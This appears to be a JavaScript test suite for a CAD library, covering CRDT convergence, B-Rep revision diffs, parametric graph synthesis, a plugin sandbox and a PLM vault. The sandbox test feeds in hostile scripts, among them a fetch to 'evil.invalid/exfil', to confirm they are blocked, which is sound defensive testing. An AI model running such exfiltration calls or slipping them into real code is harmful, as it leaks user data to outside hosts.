import test from 'node:test';
import assert from 'node:assert/strict';
import {
  FeatureGraphCrdt,
  computeGeometryDiff,
  resolveReviewPin,
  computeBrepFingerprint,
  computeBrepRevisionDiff,
  anchorReviewPinOnBrep,
  rebindReviewPinOnBrep,
  renderBrepRevisionDiffSvg,
  evaluateCadPart,
  booleanAnalytic,
  synthesizeParametricGraph,
  checkCopilotGraphDfm,
  autoRepairGraphDfm,
  computeParameterImpact,
  renderCopilotFeatureDagSvg,
  compileCopilotGraphToBrep,
  runCopilot30PromptBenchmark,
  CadNodeGraphEngine,
  compileNodeGraphToTypeScript,
  parseTypeScriptToNodeGraph,
  runSandboxedCadScript,
  generateCustomFeatureUiBindings,
  packagePluginForMarketplace,
  buildAcousticDiffuserNodeGraph,
  renderNodeGraphSvg,
  PlmVault,
} from '../dist/index.js';

test('#1563 FeatureGraphCrdt converges deterministically across peers, computes 3D geometry diff & re-anchors review pins', () => {
  const peerA = new FeatureGraphCrdt('peer-A');
  const peerB = new FeatureGraphCrdt('peer-B');

  const op1 = peerA.upsertFeature('f1', 'extrude', { height: 10 }, 1, 1000);
  const op2 = peerB.upsertFeature('f2', 'fillet', { radius: 2 }, 2, 1005);
  const op3 = peerB.upsertFeature('f1', 'extrude', { height: 15 }, 1, 1010);

  peerA.mergeState([op2, op3]);
  peerB.mergeState([op1]);

  assert.deepEqual(peerA.getActiveFeatures(), peerB.getActiveFeatures());
  assert.equal(peerA.getActiveFeatures().find(f => f.id === 'f1')?.params.height, 15);

  const diff = computeGeometryDiff(
    [{ id: 'body_0', volumeMM3: 1000, centroid: [0, 0, 5], faceIds: ['f0', 'f1'] }],
    [
      { id: 'body_0', volumeMM3: 1200, centroid: [0, 0, 6], faceIds: ['f0', 'f1'] },
      { id: 'boss_1', volumeMM3: 150, centroid: [10, 0, 12], faceIds: ['f2'] },
    ],
  );
  assert.deepEqual(diff.added, ['boss_1']);
  assert.deepEqual(diff.modified, ['body_0']);
  assert.equal(diff.totalVolumeDeltaMM3, 350);

  const pin = {
    id: 'pin-1',
    faceTnpId: 'extrude.top',
    localUv: [0.5, 0.5],
    worldPositionMM: [0, 0, 10],
    author: 'alice',
    resolved: false,
    comments: [{ id: 'c1', author: 'alice', text: 'Add 2mm fillet', timestampMs: 1000 }],
  };
  const anchored = resolveReviewPin(pin, (id) => (id === 'extrude.top' ? [0, 0, 15] : null));
  assert.equal(anchored.attached, true);
  assert.deepEqual(anchored.pin.worldPositionMM, [0, 0, 15]);
});

test('#1563 per-parameter CRDT Strong Eventual Consistency (identical B-Rep hash) + TNP v3 B-Rep diff & pin rebinding', () => {
  // 1. Concurrent per-parameter edits on SAME feature by 3 peers delivered in scrambled orders
  const alice = new FeatureGraphCrdt('peer-alice');
  const bob = new FeatureGraphCrdt('peer-bob');
  const carol = new FeatureGraphCrdt('peer-carol');

  const initOp = alice.upsertFeature('housing', 'extrude', { width: 80, depth: 50, height: 18 }, 1, 1000);
  bob.mergeState([initOp]);
  carol.mergeState([initOp]);

  // Concurrent edits: Alice widens X=80->96, Bob raises Z=18->24, Carol adds boss feature
  const opAliceW = alice.updateFeatureParam('housing', 'width', 96, 1010);
  const opBobH = bob.updateFeatureParam('housing', 'height', 24, 1012);
  const opCarolBoss = carol.upsertFeature('boss', 'cylinder', { cx: 48, cy: 25, radius: 12, height: 10 }, 2, 1015);

  // Deliver in completely different orders
  alice.mergeState([opCarolBoss, opBobH]);
  bob.mergeState([opAliceW, opCarolBoss]);
  carol.mergeState([opBobH, opAliceW, opAliceW]); // duplicate op idempotency check!

  assert.equal(alice.stateDigest(), bob.stateDigest());
  assert.equal(bob.stateDigest(), carol.stateDigest());

  const mergedHousing = alice.getActiveFeatures().find(f => f.id === 'housing');
  assert.equal(mergedHousing.params.width, 96, 'Alice width edit preserved');
  assert.equal(mergedHousing.params.height, 24, 'Bob height edit preserved without clobbering Alice');
  assert.equal(mergedHousing.params.depth, 50);

  // 2. Build real B-Reps from each peer's converged CRDT state -> 100% identical B-Rep hash
  const buildFromCrdt = (crdt) => {
    const h = crdt.getActiveFeatures().find(f => f.id === 'housing').params;
    const base = evaluateCadPart({
      format: 'barocss-cad-part', version: 1, units: 'mm', parameters: {},
      features: [
        { id: 'sk', kind: 'sketch', profile: 'rectangle', min: [0, 0], max: [h.width, h.depth] },
        { id: 'ex', kind: 'extrude', sketch: 'sk', height: h.height, from: 0 },
      ],
    }).outputs[0].brep;
    const boss = crdt.getActiveFeatures().find(f => f.id === 'boss');
    if (!boss) return base;
    const bp = boss.params;
    const bossCyl = evaluateCadPart({
      format: 'barocss-cad-part', version: 1, units: 'mm', parameters: {},
      features: [
        { id: 'bsk', kind: 'sketch', profile: 'circle', center: [bp.cx, bp.cy], radius: bp.radius },
        { id: 'bex', kind: 'extrude', sketch: 'bsk', height: bp.height, from: h.height },
      ],
    }).outputs[0].brep;
    return booleanAnalytic(base, bossCyl, 'union', { id: 'merged_part' });
  };

  const rev0 = evaluateCadPart({
    format: 'barocss-cad-part', version: 1, units: 'mm', parameters: {},
    features: [
      { id: 'sk', kind: 'sketch', profile: 'rectangle', min: [0, 0], max: [80, 50] },
      { id: 'ex', kind: 'extrude', sketch: 'sk', height: 18, from: 0 },
    ],
  }).outputs[0].brep;
  const revAlice = buildFromCrdt(alice);
  const revBob = buildFromCrdt(bob);
  const revCarol = buildFromCrdt(carol);

  assert.equal(computeBrepFingerprint(revAlice), computeBrepFingerprint(revBob));
  assert.equal(computeBrepFingerprint(revBob), computeBrepFingerprint(revCarol));

  // 3. Real B-Rep Revision Diff + TNP v3 Review Pin Rebinding
  const pinTop = anchorReviewPinOnBrep(rev0, {
    id: 'PIN-1', faceSelector: 'ex.top', author: 'alice', comment: 'Check boss clearance',
  });
  const pinSide = anchorReviewPinOnBrep(rev0, {
    id: 'PIN-2', faceSelector: 'ex.side1', author: 'bob', comment: 'Machining datum B',
  });
  const diff = computeBrepRevisionDiff(rev0, revAlice);
  assert.ok(diff.addedFaceIds.length >= 2, 'added boss faces detected');
  assert.ok(diff.modifiedFaceIds.length >= 1, 'modified housing faces detected');
  assert.ok(diff.volumeDeltaMM3 > 40_000);
  assert.ok(diff.addedVolumeMM3 > 40_000);

  const rebound1 = rebindReviewPinOnBrep(rev0, revAlice, pinTop);
  const rebound2 = rebindReviewPinOnBrep(rev0, revAlice, pinSide);
  assert.equal(rebound1.attached, true);
  assert.equal(rebound2.attached, true);
  assert.ok(Math.abs(rebound1.pin.worldPositionMM[2] - 24) < 0.1, `top pin moved Z=18->24 (got ${rebound1.pin.worldPositionMM[2]})`);

  const svg = renderBrepRevisionDiffSvg(rev0, revAlice, diff, [rebound1, rebound2]);
  assert.ok(svg.startsWith('<svg') && svg.includes('3D B-REP DIFF') && svg.includes('PIN-1'));
});

test('#1567 synthesizeParametricGraph & autoRepairGraphDfm generate and auto-fix DFM-compliant parametric graphs', () => {
  const graph = synthesizeParametricGraph('80x50x25 mm ABS injection enclosure with 0.6 mm wall and 4 M1 holes');
  assert.equal(graph.process, 'injection');
  assert.equal(graph.material, 'abs');
  assert.ok(graph.parameters.some(p => p.name === 'W' && p.valueMM === 80));
  assert.ok(graph.features.some(f => f.kind === 'draft'));

  const violations = checkCopilotGraphDfm(graph);
  assert.ok(violations.length >= 2, 'expected min-wall and min-hole-diameter violations');

  const repair = autoRepairGraphDfm(graph);
  assert.equal(repair.fullyResolved, true);
  assert.equal(repair.violationsAfter.length, 0);
  assert.ok(repair.appliedFixes.length >= 2);

  // Korean flange + 608 bearing seat standard library mapping + parameter impact + Feature-DAG SVG
  const flange = synthesizeParametricGraph('M6 볼트 4개 플랜지, 608 베어링 시트 Ø22 mm CNC 알루미늄');
  assert.equal(flange.family, 'flange');
  assert.equal(flange.standardLibraryRef, 'bearing.ts (ISO 608)');
  const impact = computeParameterImpact(flange, 'W');
  assert.ok(impact.includes('sketch_base') && impact.includes('extrude_main'));
  const dagSvg = renderCopilotFeatureDagSvg(flange, { highlightedParam: 'W' });
  assert.ok(dagSvg.startsWith('<svg') && dagSvg.includes('FEATURE DAG'));

  const compiled = compileCopilotGraphToBrep(flange);
  assert.equal(compiled.check.valid, true);
  assert.ok(compiled.holeCountBuilt >= 5, 'expected center bearing bore + 4 M6 bolt-circle holes');

  // Full 30-prompt benchmark: >=90% first-pass valid B-Rep & >=95% DFM resolution
  const bench = runCopilot30PromptBenchmark();
  assert.equal(bench.qualified, true);
  assert.equal(bench.totalPrompts, 30);
  assert.ok(bench.firstPassBrepValidRatePct >= 90);
  assert.ok(bench.dfmResolutionRatePct >= 95);
});

test('#1579 CadNodeGraphEngine evaluates DAG visual scripts and enforces plugin sandbox capabilities', () => {
  const engine = new CadNodeGraphEngine(['read-geometry', 'emit-features', 'read-parameters']);
  engine.registerPlugin({
    id: 'rib-generator',
    version: '1.0.0',
    capabilities: ['emit-features'],
    nodes: [{
      type: 'custom.rib',
      requiredCapabilities: ['emit-features'],
      evaluate: (inputs) => ({ kind: 'rib', lengthMM: Number(inputs.len ?? 10) }),
    }],
  });

  const res = engine.evaluate({
    nodes: [
      { id: 'w', type: 'const.number', config: { value: 20 } },
      { id: 's', type: 'const.number', config: { value: 2 } },
      { id: 'len', type: 'math.mul' },
      { id: 'rib', type: 'custom.rib' },
    ],
    edges: [
      { fromNode: 'w', toNode: 'len', toPort: 'a' },
      { fromNode: 's', toNode: 'len', toPort: 'b' },
      { fromNode: 'len', toNode: 'rib', toPort: 'len' },
    ],
  });
  assert.deepEqual(res.outputs.get('rib'), { kind: 'rib', lengthMM: 40 });

  assert.throws(() => engine.registerPlugin({
    id: 'bad-exporter',
    version: '1.0.0',
    capabilities: ['export-mesh'],
    nodes: [],
  }), /ungranted capability/);
});

test('#1579 61-node acoustic diffuser incremental dirty-propagation (<50ms), Graph<->TS sync, 5/5 sandbox blocks & UI/marketplace SDK', () => {
  const engine = new CadNodeGraphEngine(['read-geometry', 'emit-features', 'read-parameters']);
  const graph = buildAcousticDiffuserNodeGraph({ panelWidthMM: 280, waveAmplitudeMM: 44, qrdPrime: 7 });
  assert.ok(graph.nodes.length >= 50, `expected >= 50 nodes, got ${graph.nodes.length}`);

  // Cold full evaluation
  const cold = engine.evaluateIncremental(graph);
  assert.equal(cold.recomputedCount, graph.nodes.length);
  const asm = cold.outputs.get('g_assembly');
  assert.equal(asm.cells.length, 49);

  // Incremental drag on frame width: ALL 49 field cell nodes remain 100% cached!
  const frameDragged = buildAcousticDiffuserNodeGraph({ panelWidthMM: 320, waveAmplitudeMM: 44, qrdPrime: 7 });
  const incFrame = engine.evaluateIncremental(frameDragged);
  assert.ok(incFrame.elapsedMs < 50, `incremental frame drag ${incFrame.elapsedMs}ms >= 50ms`);
  assert.ok(incFrame.cachedCount >= 55, `expected >= 55 cached nodes, got ${incFrame.cachedCount}`);
  assert.ok(incFrame.recomputedCount <= 5, `expected <= 5 dirty nodes, got ${incFrame.recomputedCount}`);

  // Incremental drag on wave amplitude: frame branch stays cached & < 50 ms!
  const ampDragged = buildAcousticDiffuserNodeGraph({ panelWidthMM: 320, waveAmplitudeMM: 62, qrdPrime: 7 });
  const incAmp = engine.evaluateIncremental(ampDragged);
  assert.ok(incAmp.elapsedMs < 50, `incremental amp drag ${incAmp.elapsedMs}ms >= 50ms`);
  assert.ok(incAmp.cachedNodeIds.includes('g_frame'), 'frame branch should stay cached on wave slider drag');

  // Bidirectional Node Graph <-> TypeScript round-trip sync
  const tsSource = compileNodeGraphToTypeScript(ampDragged);
  assert.ok(tsSource.includes('export function buildParametricModel'));
  const roundTripped = parseTypeScriptToNodeGraph(tsSource);
  assert.equal(roundTripped.nodes.length, ampDragged.nodes.length);
  assert.equal(roundTripped.edges.length, ampDragged.edges.length);
  const rtEngine = new CadNodeGraphEngine(['read-geometry', 'emit-features', 'read-parameters']);
  const rtEval = rtEngine.evaluate(roundTripped);
  assert.deepEqual(rtEval.outputs.get('g_assembly'), incAmp.outputs.get('g_assembly'));

  // Sandboxed script execution: valid script passes + 5/5 hostile scripts blocked
  const safeRes = runSandboxedCadScript(
    'let total = 0; for (let i = 0; i < 4; i++) { ctx.allocBytes(256); ctx.emitSolid({ kind: "box", faces: 6 }); total += ctx.params.step; } return total;',
    { step: 12 },
  );
  assert.equal(safeRes.ok, true);
  assert.equal(safeRes.value, 48);
  assert.equal(safeRes.solidsEmitted, 4);

  const infLoop = runSandboxedCadScript('while (true) { }', {}, { maxLoopIterations: 500 });
  assert.equal(infLoop.ok, false);
  assert.equal(infLoop.violation.code, 'INFINITE_LOOP');

  const domAttack = runSandboxedCadScript('return window.location.href;');
  assert.equal(domAttack.ok, false);
  assert.equal(domAttack.violation.code, 'FORBIDDEN_API');

  const netAttack = runSandboxedCadScript('return fetch("https://evil.invalid/exfil");');
  assert.equal(netAttack.ok, false);
  assert.equal(netAttack.violation.code, 'FORBIDDEN_API');

  const memAttack = runSandboxedCadScript('ctx.allocBytes(16 * 1024 * 1024); return 1;', {}, { maxMemoryBytes: 1024 * 1024 });
  assert.equal(memAttack.ok, false);
  assert.equal(memAttack.violation.code, 'MEMORY_BUDGET');

  const geomAttack = runSandboxedCadScript('for (let i = 0; i < 10; i++) { ctx.emitSolid({ kind: "box", faces: 6 }); }', {}, { maxSolids: 4 });
  assert.equal(geomAttack.ok, false);
  assert.equal(geomAttack.violation.code, 'GEOMETRY_BUDGET');

  // Custom feature UI auto-binding + version-pinned Marketplace package
  const manifest = {
    id: 'acoustic.qrd-diffuser',
    name: 'QRD Acoustic Diffuser',
    version: '1.2.0',
    capabilities: ['read-parameters', 'emit-features'],
    parameters: [
      { id: 'panelWidthMM', label: 'Panel Width', kind: 'length', min: 160, max: 600, step: 10, defaultValue: 280, gizmo: 'linear-x' },
      { id: 'waveAmplitudeMM', label: 'Wave Amplitude', kind: 'length', min: 10, max: 90, step: 2, defaultValue: 44, gizmo: 'linear-z' },
      { id: 'twistAngleDeg', label: 'Twist Angle', kind: 'angle', min: -45, max: 45, step: 1, defaultValue: 0, gizmo: 'radial' },
      { id: 'mirrorSymmetry', label: 'Mirror Symmetry', kind: 'toggle', defaultValue: true, gizmo: 'none' },
      { id: 'mountFace', label: 'Mount Face', kind: 'face-selector', defaultValue: 'base.top', gizmo: 'none' },
    ],
    nodes: [{ type: 'acoustic.qrdWell', requiredCapabilities: ['emit-features'], evaluate: () => ({ ok: true }) }],
  };
  const ui = generateCustomFeatureUiBindings(manifest);
  assert.equal(ui.controls.length, 5);
  assert.equal(ui.gizmos.length, 3);
  const pkg = packagePluginForMarketplace(manifest);
  assert.ok(pkg.pinnedRef.startsWith('acoustic.qrd-diffuser@1.2.0#'));
  assert.equal(pkg.verifiedDeterministic, true);

  const svg = renderNodeGraphSvg(ampDragged, incAmp);
  assert.ok(svg.startsWith('<svg') && svg.includes('NODE GRAPH'));
});

test('#1588 PlmVault computes multi-level BOM rollups, Where-Used ECO impact, and approval workflow', () => {
  const vault = new PlmVault();
  vault.addRevision({ partId: 'M3_BOLT', revision: 'A', name: 'M3x10 Screw', unitMassG: 1.5, children: [], requiredApprovals: 1 });
  vault.addRevision({
    partId: 'BRACKET_SUB', revision: 'A', name: 'Bracket Subassembly', unitMassG: 20,
    children: [{ partId: 'M3_BOLT', revision: 'A', qty: 4 }], requiredApprovals: 1,
  });
  vault.addRevision({
    partId: 'ROBOT_ARM', revision: 'A', name: 'Robot Arm Top', unitMassG: 100,
    children: [{ partId: 'BRACKET_SUB', revision: 'A', qty: 2 }], requiredApprovals: 2,
  });

  const bom = vault.computeIndentedBom('ROBOT_ARM', 'A');
  // 100 + 2 * (20 + 4 * 1.5) = 100 + 52 = 152 g
  assert.equal(bom.totalMassG, 152);
  assert.equal(bom.lines.find(l => l.partId === 'M3_BOLT')?.extendedQty, 8);

  const impact = vault.whereUsedImpact('M3_BOLT');
  assert.deepEqual(impact.directParents, ['BRACKET_SUB']);
  assert.deepEqual(impact.affectedTopAssemblies, ['ROBOT_ARM']);

  vault.submitForReview('ROBOT_ARM', 'A');
  assert.equal(vault.approve('ROBOT_ARM', 'A', 'lead-eng').state, 'IN_REVIEW');
  assert.equal(vault.approve('ROBOT_ARM', 'A', 'qa-mgr').state, 'RELEASED');
});
